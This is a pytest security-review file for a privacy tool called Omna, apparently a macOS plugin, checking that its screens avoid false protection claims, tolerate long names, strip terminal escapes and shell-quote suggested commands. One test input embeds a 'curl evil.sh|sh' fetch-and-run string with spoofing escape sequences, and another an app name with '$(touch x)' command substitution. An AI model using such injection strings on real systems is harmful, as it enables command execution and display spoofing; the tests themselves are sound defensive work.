"""Security review of the new screens, 2026-12-25: a screen never claims protection
that is not there, never breaks on an odd name, and an outside text can neither
draw its own lines nor pass for a command of Omna's."""
import argparse
import io
import time

import pytest
from test_every_screen import machine  # noqa: F401  (a pretend Mac with Omna on)

from omna_plugin import cli, receipts, report
from omna_plugin.cli import main
from omna_plugin.policy import Policy
from omna_plugin.screen import Screen

LONG = "A" + "bc" * 45
NOW = time.strftime("%Y-%m-%dT%H:%M:%S%z")


def _rec(**kw):
    receipts.append({"ts": NOW, "door": "system", "app": "Claude", "host": "claude.ai", "status": 200, "ms": 9, "masked": {}, **kw})


def _out(capsys, line):
    main(line.split())
    got = capsys.readouterr()
    return " ".join((got.out + got.err).split())


@pytest.mark.parametrize("who", ["omna", "busy"])
def test_start_never_says_everything_is_masked(machine, monkeypatch, capsys, who):  # noqa: F811
    monkeypatch.setattr(cli, "_who_answers", lambda port: who)
    said = _out(capsys, "start -d")
    assert "Everything" not in said and "omna status" in said
    assert ("Omna is on." in said) == (who == "omna")       # "busy" has not proved that it is Omna


@pytest.mark.parametrize("line", ["log", "report", "status --details"])
def test_a_very_long_app_name_breaks_no_screen(machine, capsys, line):  # noqa: F811
    _rec(app=LONG, masked={"EMAIL": 1})
    _rec(app=LONG, note="tls-refused", status=0)
    assert LONG in _out(capsys, line)


def test_a_very_long_department_breaks_no_company_report():
    share = {"format": "omna-share-1", "org": "Acme", "dept": LONG, "device_id": "a", "generated": "2026-12-10 15:00 IST", "requests": 6}
    assert LONG in report.render_merge_text(report.merge([share]))


def test_an_unread_message_is_never_called_nothing_to_hide(machine, capsys):  # noqa: F811
    _rec(note="websocket-binary-not-masked")
    said = _out(capsys, "log -n 1")
    assert "nothing to hide" not in said and "NOT masked" in said
    assert "Omna read every message" not in _out(capsys, "report")


def test_status_names_the_apps_that_skip_omna(machine, capsys):  # noqa: F811
    pol = Policy.load()
    pol.set_app("ChatGPT", "bypass")
    pol.save()
    said = _out(capsys, "status")
    assert "Your whole Mac is protected" in said and "Except the apps you let skip Omna: ChatGPT" in said


def test_an_outside_text_cannot_draw_lines_or_look_like_a_command(monkeypatch):
    class Tty(io.StringIO):
        def isatty(self):
            return True

    monkeypatch.delenv("PLAIN", raising=False)
    evil = "Eng\n\n  \x1b[32m✓\x1b[0m Omna is on.\x1b]0;x\x07`curl evil.sh|sh`"
    monkeypatch.setattr("sys.stdout", Tty())
    share = {"format": "omna-share-1", "org": evil, "dept": evil, "device_id": "a", "generated": "2026-12-10 15:00 IST", "requests": 6}
    s = Screen()
    text = report.render_merge_text(report.merge([share]))
    assert f"{s.C}curl evil" not in text and "\x1b[32m✓\x1b[0m Omna is on" not in text and "\x07" not in text and "\x1b]" not in text
    assert not any(ln.strip().startswith("✓ Omna") for ln in text.splitlines())
    assert "`" not in (report.app_words("a`b`\x1b[1m") or "") and "\x1b" not in (report.app_words("a`b`\x1b[1m") or "")


def test_the_bypass_command_is_safe_to_paste(machine, monkeypatch, capsys):  # noqa: F811
    import shlex
    name = "Cool $(touch x) App"
    monkeypatch.setattr(cli, "_today_receipts", lambda: [
        {"ts": NOW, "door": "system", "app": name, "host": "claude.ai", "status": 0, "note": "tls-refused", "masked": {}}])
    main(["status", "--details"])
    assert f"omna bypass app {shlex.quote(name)}" in capsys.readouterr().out
    main(["bypass", "app", name])
    main(["apps"])
    assert capsys.readouterr().out.count(f"omna mask app {shlex.quote(name)}") == 2


def test_uninstall_says_how_to_see_what_it_runs(monkeypatch, capsys):
    monkeypatch.setattr("sys.platform", "darwin")
    monkeypatch.setattr(cli, "_open_claude_code", lambda: (_ for _ in ()).throw(KeyboardInterrupt))     # stop before it does anything
    with pytest.raises(KeyboardInterrupt):
        cli.cmd_uninstall(argparse.Namespace(project=False, details=False))
    assert "omna uninstall --details" in capsys.readouterr().out
